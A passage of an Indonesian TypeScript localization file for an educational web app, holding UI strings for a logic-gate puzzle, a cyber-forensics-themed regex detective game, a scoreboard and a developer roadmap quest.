			collapsedLabel: 'TOOLBOX',
			mobileExpandLabel: '+ Tambah Gerbang Logika (Toolbox)',
			expandBtn: '▼ Buka',
			searchPlaceholder: 'Cari komponen...',
			categories: {
				inputsTiming: 'INPUT & PEWAKTU',
				logicGates: 'GERBANG LOGIKA',
				outputsSecurity: 'OUTPUT & KEAMANAN'
			},
			items: {
				SWITCH: 'Sakelar Toggle (0/1)',
				CLOCK: 'Pulsa Clock (1Hz)',
				AND: 'Gerbang AND',
				OR: 'Gerbang OR',
				NOT: 'Gerbang NOT',
				XOR: 'Gerbang XOR',
				NAND: 'Gerbang NAND',
				NOR: 'Gerbang NOR',
				XNOR: 'Gerbang XNOR',
				BULB: 'Lampu Indikator',
				VAULT: 'Kunci Brankas Rahasia',
				DISPLAY_4BIT: 'Tampilan Output 4-Bit'
			},
			hintClick: 'Klik',
			hintOr: 'atau',
			hintDrag: 'Tarik',
			hintSuffix: 'gerbang logika ke papan sirkuit di tengah.'
		},
		handbook: {
			modalTitle: 'Buku Panduan Gerbang Logika 101 — Referensi WiraLab',
			wiringTitle: 'Cara Menyambung Kabel:',
			wiringInstructions: 'Klik lingkaran pin Output (di sisi kanan sakelar/gerbang), lalu klik lingkaran pin Input (di sisi kiri gerbang/lampu/brankas). Klik pada kabel kapan saja untuk memutusnya.',
			gates: {
				AND: {
					name: 'Gerbang AND',
					summary: 'Menghasilkan 1 hanya apabila KEDUA input bernilai 1.'
				},
				OR: {
					name: 'Gerbang OR',
					summary: 'Menghasilkan 1 apabila minimal salah satu input bernilai 1.'
				},
				NOT: {
					name: 'Gerbang NOT (Inverter)',
					summary: 'Membalik nilai sinyal biner dari 0 ke 1 atau sebaliknya.'
				},
				XOR: {
					name: 'Gerbang XOR (Exclusive OR)',
					summary: 'Menghasilkan 1 hanya jika kedua input memiliki nilai yang berbeda.'
				},
				NAND: {
					name: 'Gerbang NAND',
					summary: 'Kebalikan dari AND: hanya menghasilkan 0 saat kedua input 1.'
				},
				NOR: {
					name: 'Gerbang NOR',
					summary: 'Kebalikan dari OR: menghasilkan 1 hanya saat kedua input 0.'
				},
				XNOR: {
					name: 'Gerbang XNOR',
					summary: 'Menghasilkan 1 apabila kedua input bernilai SAMA (0-0 atau 1-1).'
				}
			}
		},
		smartTips: [
			'Tip 1/9 (Gerbang AND): Output menyala (1) HANYA jika SEMUA input bernilai 1.',
			'Tip 2/9 (Gerbang OR): Output menyala (1) jika SALAH SATU atau kedua input bernilai 1.',
			'Tip 3/9 (Gerbang NOT): Pembalik sinyal! Mengubah 1 menjadi 0, dan 0 menjadi 1.',
			'Tip 4/9 (Gerbang XOR): Output menyala (1) HANYA jika kedua input BERBEDA (1 dan 0).',
			'Tip 5/9 (Pintasan Duplikat): Klik gerbang di papan lalu tekan Ctrl+D untuk duplikat cepat!',
			'Tip 6/9 (Salin, Potong & Tempel): Gunakan Ctrl+C, Ctrl+X, dan Ctrl+V untuk menyalin/memindah gerbang.',
			'Tip 7/9 (Hapus Komponen): Pilih gerbang lalu tekan tombol Delete atau Backspace untuk menghapus.',
			'Tip 8/9 (Zoom & Geser Kanvas): Gunakan Ctrl + Scroll Wheel untuk Zoom, dan tarik area kosong untuk geser papan.',
			'Tip 9/9 (Putus Kabel & Papan Kosong): Klik kabel mana saja untuk memutusnya. Mulai Level 6, tarik gerbang dari Toolbox kiri!'
		],
		smartTipsPrevTitle: 'Tip Sebelumnya',
		smartTipsNextTitle: 'Tip Berikutnya',
		mission: {
			collapseTitle: 'Lipat Arahan Misi',
			expandTitle: 'Buka Arahan Misi',
			collapsedLabel: 'MISI',
			mobileTitle: 'Arahan Misi',
			expandBtn: '▲ Buka',
			gateSuffix: 'GERBANG',
			liveCheck: 'Cek Langsung',
			checklistGatePath: (gates: string) => `Gerbang ${gates} terpasang di jalur`,
			checklistTruthTable: 'Seluruh logika Truth Table terverifikasi',
			checklistVaultUnlocked: 'Lampu Indikator & Brankas Rahasia terbuka (1)',
			hideHint: 'Sembunyikan Petunjuk',
			showHint: 'Tampilkan Petunjuk Rangkaian',
			verifyCompleteBtn: 'VERIFIKASI & SELESAIKAN LEVEL',
			wireToUnlockBtn: 'Rangkai Sirkuit untuk Membuka',
			addGatesBtn: '+ Tambah Gerbang',
			verifyShortBtn: 'Verifikasi & Selesaikan',
			vaultLockedBtn: 'Brankas Terkunci'
		},
		canvas: {
			sandboxBreadboard: 'Breadboard Sandbox',
			circuitBreadboard: 'Breadboard Sirkuit',
			pendingWireHint: 'Klik pin INPUT tujuan (ESC batal)',
			liveStatus: 'AKTIF',
			pausedStatus: 'JEDA',
			zoomTitle: 'Zoom In / Out (atau gunakan Ctrl + Scroll)',
			zoomOutTitle: 'Perkecil (-)',
			zoomResetTitle: 'Reset Zoom ke 100%',
			zoomInTitle: 'Perbesar (+)',
			exitFullscreenTitle: 'Keluar dari Layar Penuh Papan',
			enterFullscreenTitle: 'Perbesar Kanvas Papan',
			exitFullBtn: 'Keluar Penuh',
			fullBtn: 'Penuh',
			ariaLabel: 'Breadboard Sirkuit Logika',
			disconnectWireTitle: 'Klik untuk memutus kabel ini',
			deleteComponentTitle: 'Hapus Komponen',
			vaultCracked: 'BRANKAS TERBUKA',
			vaultLocked: 'TERKUNCI (0)',
			inputPinAria: (idx: number, label: string) => `Pin Input ${idx} pada ${label}`,
			inputPinTitle: (idx: number, val: number) => `Pin Input ${idx} (Nilai: ${val})`,
			outputPinAria: (label: string) => `Pin Output pada ${label}`,
			outputPinTitle: 'Pin Output (Klik ke pin input tujuan)',
			oscilloscopeTitle: '● OSILOSKOP SIRKUIT',
			activeNets: (n: number) => `${n} jalur`,
			wiresFooter: (n: number) => `Kabel: ${n}`,
			panZoomFooter: 'Ctrl+Scroll untuk Zoom • Tarik area kosong untuk geser'
		},
		exitModal: {
			title: 'Keluar LogicLab.exe',
			bodyPrefix: 'Apakah Anda yakin ingin keluar dari ',
			bodySuffix: '? Sambungan kabel yang belum disimpan akan hilang.',
			confirmBtn: 'Ya, Keluar'
		},
		vaultSolved: {
			title: 'Eksperimen Selesai - Brankas Terbobol!',
			ribbon: 'MISI SELESAI • BRANKAS TERBUKA',
			rankPrefix: 'PERINGKAT',
			circuitVerified: 'SIRKUIT TERVERIFIKASI',
			basePoints: 'Poin Dasar:',
			wireBonus: 'Bonus Efisiensi Kabel:',
			timeBonus: 'Bonus Waktu:',
			totalScore: 'TOTAL SKOR:',
			backToLab: 'Kembali ke Lab',
			nextExperiment: 'EKSPERIMEN SELANJUTNYA →',
			finishAndArchive: 'SELESAI & KEMBALI KE ARSIP',
			timeWires: (sec: number, wires: number, par: number) => `Waktu: ${sec}dtk • Kabel: ${wires}/${par}`,
			chiefArchitect: 'CHIEF ARCHITECT',
			seniorEngineer: 'SENIOR ENGINEER',
			labTechnician: 'LAB TECHNICIAN'
		}
	},
	regexDetective: {
		gameMenu: 'Game',
		resetProgress: 'Reset Progress...',
		confirmResetTitle: 'Reset semua investigasi kasus dan skor?',
		confirmBtn: 'Konfirmasi',
		cancelBtn: 'Batal',
		archiveTitle: 'Arsip Kasus Forensik Siber',
		casesSubtitle: 'Pilih berkas forensik untuk meluncurkan pemindai regex dan mengamankan bukti.',
		searchPlaceholder: 'Cari judul kasus atau kode...',
		filterAll: 'Semua',
		filterSolved: 'Terselesaikan',
		filterUnlocked: 'Tersedia',
		agentProfile: 'Dossier Agen Khusus',
		totalScore: 'Total Skor',
		casesSolved: 'Kasus Terpecahkan',
		handbookBtn: 'Buku Panduan Regex',
		closeHandbook: 'Tutup Buku Panduan',
		runCase: 'Buka Berkas Kasus',
		backToArchive: 'Kembali ke Kasus',
		regexInputPlaceholder: 'Masukkan pola regex (contoh: EGG-\\d{4})...',
		caseSolvedTitle: 'Bukti Ditemukan & Kasus Terpecahkan!',
		nextCase: 'Kasus Berikutnya',
		retryCase: 'Coba Lagi',
		briefingLabel: 'Briefing Misi',
		evidenceFileLabel: 'Berkas Bukti',
		clueHintLabel: 'Petunjuk & Clue',
		radarLabel: 'Radar Target',
		evidenceLocker: 'Loker Bukti',
		fieldManual: 'Panduan Lapangan',
		detective: 'Detektif:',
		radar: 'Radar:',
		target: 'Target',
		captured: 'Tertangkap',
		trap: 'Jebakan',
		syntaxError: 'Sintaks Rusak',
		falseLeadCaptured: 'Jebakan Tertangkap!',
		readyToVerify: 'Siap Diverifikasi!',
		scanning: 'Memindai...',
		missionStatus: 'Status Misi & Objektif',
		clue: 'Petunjuk:',
		cluesMatched: 'Petunjuk Cocok',
		timer: 'Waktu',
		estScore: 'Est. Skor',
		patternCracker: 'Pemecah Pola Regex:',
		testMatchBtn: 'UJI KECOCOKAN',
		hintBtn: 'PETUNJUK (-150)',
		hintsTitle: 'Petunjuk Detektif',
		toolPalette: 'Palet Alat:',
		failure: {
			emptyQuery: {
				title: 'KOSONG',
				subtitle: 'Pola RegEx masih kosong!',
				banner: 'Masukkan pola RegEx terlebih dahulu atau klik balok bantuan di bawah.'
			},
			syntaxError: {
				title: 'SINTAKS RUSAK',
				subtitle: 'Struktur RegEx rusak!',
				banner: 'Sintaks RegEx tidak valid. Periksa tanda kurung atau escape.'
			},
			falseLead: {
				title: 'JEBAKAN!',
				subtitle: 'Bukti terkontaminasi jebakan merah!',
				banner: 'Pola terlalu luas! Periksa teks yang menyala MERAH di dokumen bukti—itu jebakan yang harus disingkirkan.'
			},
			incomplete: (matched: number, expected: number) => ({
				title: 'BELUM LENGKAP',
				subtitle: `Baru ${matched} dari ${expected} bukti`,
				banner: `Target belum lengkap (${matched}/${expected} clue ditemukan). Perluas atau sesuaikan polamu.`
			}),
			allHintsUsed: 'Semua petunjuk lapangan untuk kasus ini sudah dibuka.'
		},
		matchesFound: (n: number, expected: number) => `${n} / ${expected} kecocokan terverifikasi`,
		cases: {
			1: {
				title: 'Pencurian Telur Emas',
				briefing: 'Sindikat penyelundup menyisipkan nomor seri palsu. Isolasi hanya kode telur asli yang diawali "EGG-" diikuti tepat 4 angka.',
				clueHintText: 'Diawali "EGG-" lalu 4 digit angka.',
				hints: ['Gunakan \\d untuk angka.', 'Gunakan {4} untuk panjang tepat 4.']
			},
			2: {
				title: 'Menyaring Email Pelaku',
				briefing: 'Saring seluruh email internal berakhiran @horizon.ac.id dari log komunikasi.',
				clueHintText: 'Tangkap nama pengguna di sebelah kiri @, lalu domain @horizon.ac.id.',
				hints: ['Gunakan [\\w.]+ untuk username.', 'Gunakan \\. untuk titik literal.']
			},
			3: {
				title: 'Menemukan IP Penyerang',
				briefing: 'Ekstrak seluruh alamat IPv4 valid (empat blok angka 1–3 digit yang dipisahkan titik).',
				clueHintText: 'Format IPv4 terdiri dari 4 blok angka dan 3 titik.',
				hints: ['Gunakan {1,3} untuk panjang 1-3 digit.', 'Pisahkan dengan \\.']
			},
			4: {
				title: 'Payload Token Berbahaya',
				briefing: 'Amankan token valid yang diawali "#TOKEN_", diikuti 8 karakter kapital/angka, lalu "!".',
				clueHintText: 'Kunci pola #TOKEN_ lalu 8 huruf kapital/angka, lalu !.',
				hints: ['Gunakan grup [A-Z0-9].', 'Berikan quantifier {8}.']
			},
			5: {
				title: 'Bobol Brankas Telur Utama',
				briefing: 'Tangkap kunci berformat "VAULT-", 3 huruf kapital divisi, tanda hubung, dan 4 digit PIN.',
				clueHintText: 'Pola awalan VAULT-, lalu 3 huruf kapital, dan 4 angka.',
				hints: ['Pisahkan 3 segmen dengan strip.', 'Hati-hati dengan huruf kecil.']
			},
			6: {
				title: 'Anomali Log Waktu',
				briefing: 'Cari format waktu spesifik HH:MM:SS yang tercatat dalam log aktivitas malam hari.',
				clueHintText: 'Tiga pasang angka 2 digit dipisahkan oleh titik dua.',
				hints: ['Angka 2 digit = \\d{2}', 'Pemisah = :']
			},
			7: {
				title: 'Ponsel Sekali Pakai',
				briefing: 'Lacak nomor telepon internasional yang diawali +62 diikuti 9 hingga 13 digit angka.',
				clueHintText: 'Simbol plus harus di-escape, lalu ikuti aturan digit Indonesia.',
				hints: ['Escape tanda tambah dengan \\+', 'Rentang {9,13}']
			},
			8: {
				title: 'Hashtag Bawah Tanah',
				briefing: 'Amankan semua hashtag rahasia yang diawali # diikuti huruf, angka, atau underscore saja.',
				clueHintText: 'Karakter hashtag lalu satu atau lebih karakter kata (word character).',
				hints: ['Word character = \\w', 'Satu atau lebih = +']
			},
			9: {
				title: 'Pelat Nomor Buronan',
				briefing: 'Temukan nomor plat mobil area Jakarta (awalan B) yang memuat spasi, 1-4 angka, spasi, dan akhiran 1-3 huruf.',
				clueHintText: 'Huruf B, lalu spasi, angka fleksibel, spasi, akhiran huruf.',
				hints: ['Spasi = \\s', 'Awalan pasti = B']
			},
			10: {
				title: 'Warna Hex Tersembunyi',
				briefing: 'Hacker menyisipkan pesan di CSS. Tangkap kode warna heksadesimal (# diikuti tepat 3 atau 6 huruf a-f/A-F atau angka).',
				clueHintText: 'Simbol pagar lalu rentang a-f, A-F, 0-9 sebanyak 3 atau 6.',
				hints: ['Rentang heksa = [0-9a-fA-F]']
			},
			11: {
				title: 'Tautan Phishing',
				briefing: 'Saring URL yang mencurigakan (http atau https, domain alfanumerik, dan akhiran minimal 2 huruf).',
				clueHintText: 'http diikuti s opsional, lalu ://, domain, dan TLD.',
				hints: ['s opsional = s?', 'TLD = \\.[a-z]{2,}']
			},
			12: {
				title: 'Kebocoran Kartu Identitas',
				briefing: 'Cegah kebocoran NIK. Temukan deretan angka yang panjangnya tepat 16 digit yang berdiri sendiri.',
				clueHintText: '16 digit angka yang dibatasi oleh word boundary (bukan bagian dari nomor yang lebih panjang).',
				hints: ['Word boundary = \\b']
			},
			13: {
				title: 'Harga Pasar Gelap',
				briefing: 'Identifikasi nominal harga Rupiah yang berformat Rp diikuti angka dengan pemisah titik ribuan yang benar.',
				clueHintText: 'Rp lalu 1-3 angka, lalu grup (titik diikuti 3 angka) yang berulang.',
				hints: ['Grup tanpa capture = (?:...)']
			},
			14: {
				title: 'Tanggal yang Dimanipulasi',
				briefing: 'Temukan tanggal valid dengan format YYYY-MM-DD. Pastikan bulan (01-12) dan hari (01-31) masuk akal.',
				clueHintText: '4 digit tahun, strip, validasi bulan 01-12, strip, validasi hari 01-31.',
				hints: ['Gunakan operator OR | di dalam grup (?:...)']
			},
			15: {
				title: 'Dokumen Rahasia',
				briefing: 'Cari nama file yang hanya terdiri dari huruf, angka, atau strip, lalu berakhiran ekstensi pdf, docx, atau xlsx.',
				clueHintText: 'Karakter file, titik literal, lalu grup OR untuk 3 ekstensi tersebut.',
				hints: ['Operator OR = |']
			},
			16: {
				title: 'Koordinat GPS Liar',
				briefing: 'Amankan koordinat lintang dan bujur. Bisa mengandung minus (-), desimal, dan dipisahkan koma + spasi.',
				clueHintText: 'Minus opsional, angka, titik, angka desimal, koma, spasi opsional, bujur.',
				hints: ['Tanda minus opsional = -?']
			},
			17: {
				title: 'Alamat MAC Palsu',
				briefing: 'Lacak alamat MAC perangkat pelaku. Formatnya 6 grup yang berisi 2 karakter heksadesimal dipisahkan titik dua atau strip.',
				clueHintText: 'Ulangi grup (2 heksa lalu separator) sebanyak 5 kali, tutup dengan 2 heksa terakhir.',
				hints: ['Pengulangan 5 kali grup: (?:...){5}']
			},
			18: {
				title: 'Kata Sandi Kuat',
				briefing: 'Cari kata sandi terenkripsi yang memiliki panjang minimal 8 karakter, serta PASTI mengandung huruf besar, angka, dan simbol (!@#$%^&*).',
				clueHintText: 'Gunakan lookahead (?=.*[...]) untuk memastikan syarat terpenuhi, lalu validasi total karakter.',
				hints: ['Lookahead tidak mengonsumsi karakter, hanya mengintip.']
			},
			19: {
				title: 'Web Scraper (HTML)',
				briefing: 'Cabut tautan HTML utuh yang ada di dalam tag <a href="..."> beserta teksnya.',
				clueHintText: 'Tag pembuka a dengan atribut href, ambil isi url-nya dengan negasi [^"], lalu tag penutup.',
				hints: ['Lazy quantifier .*? menghindari penangkapan rakus (greedy).']
			},
			20: {
				title: 'Inti Akhir EGG',
				briefing: 'Ujian Akhir! Ekstrak Token Induk Base64 yang terdiri dari 12 hingga 24 karakter alfanumerik campuran dan WAJIB berakhiran "==".',
				clueHintText: 'Rentang 10 hingga 22 alfanumerik, dan paksa berakhiran == (gunakan escape).',
				hints: ['Ini saatnya memakai semua pengetahuanmu.']
			}
		},
		difficulty: {
			Tutorial: 'Tutorial',
			Easy: 'Mudah',
			Medium: 'Sedang',
			Hard: 'Sulit',
			BOSS: 'BOSS',
			'S-BOSS': 'S-BOSS'
		},
		evidenceLogTab: (matched: number, expected: number) => `Log Bukti (${matched}/${expected})`,
		missionCrackerTab: 'Misi & Pemecah',
		confidentialPrefix: 'RAHASIA',
		radarOn: 'AKTIF',
		radarOff: 'MATI',
		statusLabel: 'Status:',
		helperTokens: {
			'\\d': { label: '\\d (Digit)', desc: 'Angka 0-9' },
			'\\w': { label: '\\w (Kata)', desc: 'Huruf, angka, _' },
			'{4}': { label: '{4} (Tepat 4)', desc: 'Tepat 4 karakter' },
			'+': { label: '+ (1 atau lebih)', desc: '1 kali atau lebih' },
			'[A-Z]': { label: '[A-Z] (Kapital)', desc: 'Huruf kapital' }
		},
		tooltips: {
			partialMatch: 'Sebagian target cocok — lengkapi polanya!',
			falseLead: 'Jebakan / False Lead!',
			targetClue: 'Target clue yang harus ditangkap'
		},
		detectiveOnDuty: 'Detektif Bertugas:',
		casesCleared: 'Kasus Terpecahkan:',
		searchEvidenceLabel: 'Cari Bukti:',
		searchEvidencePlaceholder: 'Cari kasus, berkas, level...',
		filterStatusLabel: 'Filter Status:',
		filterLocked: 'Terkunci',
		manualBtn: 'Manual',
		detectiveHandbook: 'Buku Panduan Detektif',
		filesCount: (n: number) => `${n} Berkas`,
		noEvidenceFound: (q: string) => `0 Berkas bukti yang cocok dengan "${q}"`,
		badgeSolved: (score: number) => `TERSELESAIKAN (${score} pts)`,
		badgeReady: 'SIAP DIPECAHKAN',
		badgeLocked: (prevId: number) => `TERKUNCI (#${prevId})`,
		reInvestigate: 'Investigasi Ulang',
		openInvestigate: 'Buka & Investigasi',
		caseSolved: {
			title: 'Kasus Terpecahkan — Bukti Terverifikasi!',
			rankPrefix: 'PERINGKAT',
			streakBadge: (n: number) => `${n}x BERUNTUN!`,
			allEvidenceClean: 'Seluruh bukti valid terisolasi dengan 0 jebakan!',
			caseCracked: 'KASUS TERBONGKAR',
			basePoints: 'Poin Dasar:',
			timePenalty: (sec: number, pts: number) => `Penalti Waktu (${sec}dtk × 2): -${pts} pts`,
			hintPenalty: (hints: number, pts: number) => `Penalti Petunjuk (${hints} × 150): -${pts} pts`,
			totalScore: 'TOTAL SKOR KASUS:',
			callSignLabel: 'Call-Sign Detektif (Tersimpan otomatis di WiraXP):',
			backToArchives: 'Kembali ke Arsip',
			nextCase: (id: number) => `Kasus Selanjutnya (#${id})`,
			allCasesCompleted: 'SEMUA KASUS SELESAI!',
			masterSleuth: 'MASTER SLEUTH',
			seniorDetective: 'SENIOR DETECTIVE',
			fieldAgent: 'FIELD AGENT'
		},
		handbook: {
			title: 'Panduan Lapangan Detektif v1.0',
			tabHowTo: '1. Cara Bermain',
			tabCheatsheet: '2. Contekan Regex',
			tabScoring: '3. Skor Arcade',
			quickGuideTitle: 'Panduan singkat',
			quickGuideSubtitle: 'Empat langkah memecahkan kasus',
			steps: {
				s1: 'Baca target kasus pada ringkasan misi di panel kanan.',
				s2: 'Susun pola Regex di kotak input (ketik atau klik tombol token).',
				s3Before: 'Lihat teks bukti yang valid menyala ',
				s3Mark: 'kuning neon',
				s3After: ' secara real-time.',
				s4Before: 'Klik ',
				s4Button: 'UJI KECOCOKAN',
				s4After: ' setelah semua target clue terisolasi tanpa jebakan.'
			},
			tipLabel: 'Tips:',
			tipBody: {
				part1: 'Gunakan ',
				part2: ' untuk angka dan ',
				part3: ' untuk panjang tepat!'
			},
			cheatTitle: 'Token regex penting',
			cheatSubtitle: 'Simpan sebagai referensi',
			colToken: 'TOKEN',
			colMeaning: 'ARTI',
			tokens: {
				d: 'Digit (0-9)',
				w: 'Karakter kata (huruf, angka, _)',
				n: 'Jumlah tepat (tepat n kali)',
				plus: 'Satu atau lebih (1 kali atau lebih)',
				upper: 'Huruf kapital (A-Z)',
				dot: 'Titik literal (tanda titik asli)'
			},
			exampleLabel: 'Contoh:',
			exampleNote: '(4 digit, satu bukti asli)',
			scoringTitle: 'Skor Detektif Arcade',
			scoringIntro: 'Setiap kasus memiliki perhitungan poin otomatis:',
			scoringFormula: 'Skor = Base Points (1.000 / 1.500) - (Detik × 2) - (Hint × 150)',
			scoringOutro: {
				before: 'Semakin cepat kamu memecahkan pola tanpa membuka hint, semakin tinggi skor yang tersimpan di ',
				profile: 'Profil Detektif',
				mid: ' (skor minimum per kasus adalah ',
				min: '100 pts',
				after: ').'
			},
			footerBrand: 'WiraXP • Dukungan lapangan',
			understoodBtn: 'Mengerti, Kembali ke Kasus'
		}
	},
	scoreboard: {
		syncing: 'Menyinkronkan...',
		refresh: 'Segarkan',
		totalBestScore: 'Total Skor Terbaik',
		arcadeRun: 'Arcade Run (Per Kasus)',
		allCases: (appName: string) => `Semua Kasus (${appName})`,
		searchPlaceholder: 'Cari call-sign pemain...',
		rank: 'Peringkat',
		callSign: 'Call-Sign Pemain',
		application: 'Aplikasi',
		stageCase: 'Level / Kasus',
		metrics: 'Detail Metrik',
		time: 'Waktu',
		score: 'Skor',
		loadingRecords: 'Memuat data papan peringkat...',
		emptyFilterMessage: 'Belum ada catatan skor untuk filter ini. Selesaikan satu kasus untuk mencetak rekor pertama!',
		modeLabel: 'Mode:',
		modeTotalBest: 'Total Best Score per Pemain',
		modeArcadeRun: 'Arcade Run (Duplikat Nama Diizinkan)',
		showingTopRecords: (count: number) => `Menampilkan ${count} rekor teratas`,
		rankChampion: 'PERINGKAT #1 JUARA',
		rankRunnerUp: 'PERINGKAT #2 RUNNER-UP',
		rankContender: 'PERINGKAT #3 PENANTANG'
	},
	roadmapQuest: {
		playerBadge: 'Lencana Pemain',
		careerTracks: 'Jalur Karir',
		score: 'Skor:',
		totalXp: 'Total XP:',
		stars: 'Bintang:',
		explorerProfile: 'Profil Penjelajah',
		hideProfile: 'Sembunyikan Profil',
		showProfileFilter: 'Profil & Filter',
		noMatchingStations: (query: string) => `Tidak ada stasiun yang cocok dengan "${query}".`,
		nodesCleared: 'Stasiun Selesai:',
		searchPlaceholder: 'Cari HTTP, Git, Flexbox, SQL...',
		searchLabel: 'Cari Stasiun / Topik:',
		filterLabel: 'Filter Status Stasiun:',
		allStations: (n: number) => `Semua Stasiun (${n})`,
		mastered: 'Dikuasai',
		locked: 'Terkunci',
		openHandbook: 'Buka Buku Panduan',
		openSkillTree: 'Buka Peta Skill-Tree Interaktif',
		masteredBadge: 'DIKUASAI',
		readyToPlayBadge: '▶ SIAP DIMAINKAN',
		lockedBadge: (prevOrder: number) => `TERKUNCI (Selesaikan Stasiun #${prevOrder})`,
		replayStation: '↻ Main Ulang Stasiun',
		enterPlayground: '▶ Masuk Arena',
		baseXp: (xp: number) => `+${xp} Base XP`,
		backToArchive: '⬅ Arsip',
		backToMissionList: 'Kembali ke Daftar Misi',
		viewMap: 'Lihat Peta',
		nextStation: (order: number) => `Stasiun Selanjutnya (#${String(order).padStart(2, '0')})`,
		stationsAndBosses: (stations: number, bosses: number) => `${stations} STASIUN • ${bosses} BOSS`,
		lockedStationWarning: (order: number, title: string, prevOrder: number) =>
			`Stasiun #${String(order).padStart(2, '0')} (${title}) masih terkunci! Selesaikan Stasiun #${String(prevOrder).padStart(2, '0')} terlebih dahulu.`,
		finalBossReady: 'FINAL BOSS SIAP',
		solveOnRight: 'PECAHKAN DI KANAN',
		lockedFinishPrev: (order: number) => `TERKUNCI — Selesaikan #${String(order).padStart(2, '0')}`,
		currentMissionBadge: 'Misi saat ini',
		stationsPerTrack: '10 Stasiun / Jalur',
		activeMicroPuzzle: 'Micro-Puzzle Aktif',
		missionOrder: (order: number, title: string) => `Misi #${String(order).padStart(2, '0')}: ${title}`,
		howToPlayTitle: 'Cara Bermain (Langkah Demi Langkah)',
		timeLabel: 'WAKTU',
		progressLabel: (current: number, total: number) => `PROGRESS (${current}/${total})`,
		alignVerticalLabel: '2. align-items (Vertikal):',
		hintLabel: 'Petunjuk:',
		routeRejected: 'RUTE DITOLAK',
		clickGreenGateHint: 'Klik gerbang hijau di atas untuk mengirim paket!',
		hintUnlocked: '[ Petunjuk Terbuka ]',
		useHintCost: '[ ? Petunjuk (-50 XP) ]',
		exitConfirmTitle: 'Keluar RoadmapQuest.exe',
		exitConfirmBody: 'Keluar dari RoadmapQuest.exe? Stasiun yang dikuasai dan XP telah tersimpan otomatis.',
		yesExit: 'Ya, Keluar',
		cancelExit: 'Batal',
		statusBar: (callSign: string, trackTitle: string, score: number, xp: number) =>
			`Penjelajah: ${callSign} | Jalur: ${trackTitle} | WiraXP OS`,
		stationSolved: {
			finalBossCleared: 'FINAL BOSS BERHASIL DIKALAHKAN!',
			midBossDefeated: 'MID-BOSS DIKALAHKAN!',
			stationMastered: 'Stasiun Dikuasai!',
			devXp: 'XP Pengembang:',
			bannerFinalBoss: 'TELUR FINAL TERPECAHKAN!',
			bannerMidBoss: 'MID-BOSS BABAK I TUNTAS!',
			bannerCompleted: 'MISI SELESAI',
			stampFinalBoss: 'TELUR PECAH',
			stampMidBoss: 'MID-BOSS TUNTAS',
			stampMastered: 'STASIUN DIKUASAI',
			descFinalBoss: 'Luar biasa! Seluruh 10 stasiun di jalur ini berhasil ditaklukkan!',
			descMidBoss: 'Babak I tuntas! Gerbang menuju Stasiun #06–#10 telah terbuka.',
			descMastered: 'Simulasi terverifikasi! Stasiun berikutnya telah terbuka.',
			rankLabel: (rank: string) => `PERINGKAT ${rank}`,
			arcadeScore: 'Skor Arkade:'
		},
		menu: {
			file: 'File',
			backToArchive: 'Kembali ke Arsip Roadmap',
			restartActiveStation: 'Ulangi Stasiun Aktif',
			resetAllProgress: 'Reset Semua Progres Jalur...',
			exitApp: 'Keluar RoadmapQuest.exe',
			edit: 'Edit',
			clearPuzzleSlots: 'Kosongkan Slot Puzzle',
			careerTracks: 'Jalur Karir',
			simulation: 'Simulasi',
			requestHint: 'Minta Petunjuk (-50 XP)',
			resetTimerBoard: 'Reset Timer & Papan',
			help: 'Bantuan',
			openHandbook: 'Buka Buku Panduan'
		},
		handbook: {
			title: 'Buku Panduan Developer — Referensi 30 Stasiun',
			close: 'Tutup Panduan',
			tabs: {
				http: 'HTTP & Keamanan',
				git: 'Git & Frontend',
				flexbox: 'CSS Flexbox',
				backend: 'Backend & DevOps'
			},
			httpTitle: 'Contekan Kode Status HTTP (Babak I & II)',
			httpDesc200: 'Sukses (200 OK) atau resource baru dibuat (201 Created).',
			httpDesc301: 'Redirect permanen (misal HTTP port 80 ke HTTPS 443).',
			httpDesc400: 'Input klien salah (400) atau signature tidak valid (422).',
			httpDesc401: 'Belum login/token habis (401) atau akses/CORS ditolak (403).',
			httpDesc404: 'Tidak ditemukan (404), duplikat (409), rate-limit (429).',
			httpDesc500: 'Server crash (500), bad gateway (502), penuh (503), timeout (504).',
			gitTitle: 'Alur Frontend, Git & Build',
			gitSemanticHtml: 'HTML5 Semantik:',
			gitFlow: 'Git Flow:',
			gitAsyncFetch: 'Async Fetch:',
			gitDeploy: 'Production Deploy:',
			flexboxTitle: 'Perataan CSS Flexbox',
			flexboxIntroPrefix: 'Atur kombinasi dua properti ini pada container',
			flexboxIntroSuffix: ':',
			flexboxJustifyDesc: 'Sumbu horizontal (flex-start = kiri, center = tengah, flex-end = kanan).',
			flexboxAlignDesc: 'Sumbu vertikal (flex-start = atas, center = tengah, flex-end = bawah).',
			backendTitle: 'Alur Backend & Cloud DevOps',
			backendSql: 'SQL & ACID:',
			backendRedis: 'Redis Cache-Aside:',
			backendDocker: 'Docker & Terraform:',
			backendCloud: 'Rilis Cloud:'
		},
		skillTree: {
			actOneTitle: 'BABAK I — Rute Fondasi (Stasiun #01 – #05)',
			midBossAt: 'Mid-Boss di #05',
			youAreHere: 'POSISI ANDA',
			bridgeToAdvanced: 'Jembatan Menuju Penguasaan Lanjut',
			actTwoTitle: 'BABAK II — Penguasaan Produksi (Stasiun #06 – #10)',
			finalBossAt: 'Final Boss di #10'
		},
		archive: {
			hideProfile: '▲ Sembunyikan Profil',
			profileAndFilter: '▼ Profil & Filter',
			stationsAndChallenges: (trackTitle: string) => `Daftar Stasiun & Tantangan (${trackTitle})`,
			selectStationPrompt: 'Pilih stasiun untuk masuk ke Playground',
			noMatchFilter: (query: string) => `Tidak ada stasiun yang cocok dengan filter "${query}".`,
			mobileMapTab: 'Peta Skill-Tree',
			mobilePuzzleTab: 'Puzzle Aktif',
			mobileProfileTab: 'Jalur & Profil'
		},
		puzzle: {
			remove: 'Hapus',
			clickCardToInsert: 'KLIK KARTU DI BAWAH UNTUK MEMASUKKAN:',
			placed: 'TERPASANG',
			selectPlus: '+ PILIH',
			packetOf: (current: number, total: number) => `PAKET #${current} DARI ${total}`,
			chooseRightGate: 'PILIH GERBANG RESPONS YANG TEPAT:',
			selectGate: 'PILIH',
			targetZone: 'ZONA TARGET',
			justifyHorizontal: '1. justify-content (Horizontal):',
			packetPassedGate: (idx: number, endpoint: string, code: string) =>
				`Paket #${idx} (${endpoint}) berhasil lewat gerbang ${code}!`,
			wrongGateError: (code: string, prompt: string) =>
				`Gerbang ${code} salah untuk "${prompt}". Coba pilih gerbang status lain!`
		}
	},
	wiraTunes: {
		subtitle: 'Deck Audio Retro & Latar Belakang',
		deckTab: (count: number) => `DECK (${count})`,
		guidebook: 'Buku Panduan',
		backToPlayer: 'Kembali ke Pemutar Musik',
		watchOnYouTube: 'Tonton di YouTube',
